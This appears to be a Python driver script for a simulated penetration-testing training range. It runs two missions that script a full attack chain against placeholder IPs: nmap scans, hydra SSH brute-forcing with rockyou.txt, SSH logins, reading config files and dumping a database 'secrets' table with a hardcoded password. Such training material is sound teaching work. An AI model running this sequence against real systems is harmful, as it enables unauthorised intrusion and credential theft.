import sys
sys.path.insert(0, ".")
from sim.engine import RangeEngine


def run(engine, command):
    print(">", command)
    for line in engine.run(command):
        print(" ", line.text)
    print()


print("=== mission 2: weak-ssh ===")
m2 = RangeEngine.load("weak-ssh")
for command in [
    "missions",
    "nmap -sV 203.0.113.10",
    "hydra -l admin -P rockyou.txt ssh://203.0.113.10",
    "ssh admin@203.0.113.10",
    "cat /home/admin/flag.txt",
    "debrief",
]:
    run(m2, command)

print("=== mission 3: pivot ===")
m3 = RangeEngine.load("pivot")
for command in [
    "nmap -sV 192.0.2.101",
    "hydra -l wang -P rockyou.txt ssh://192.0.2.101",
    "ssh wang@192.0.2.101",
    "nmap -sV 10.0.1.20",
    "hydra -l admin -P rockyou.txt ssh://10.0.1.20",
    "ssh admin@10.0.1.20",
    "cat /var/www/html/config.php",
    'mysql -h 10.0.1.30 -u dbadmin -p S3cretDb! -e "select * from secrets"',
    "debrief",
]:
    run(m3, command)
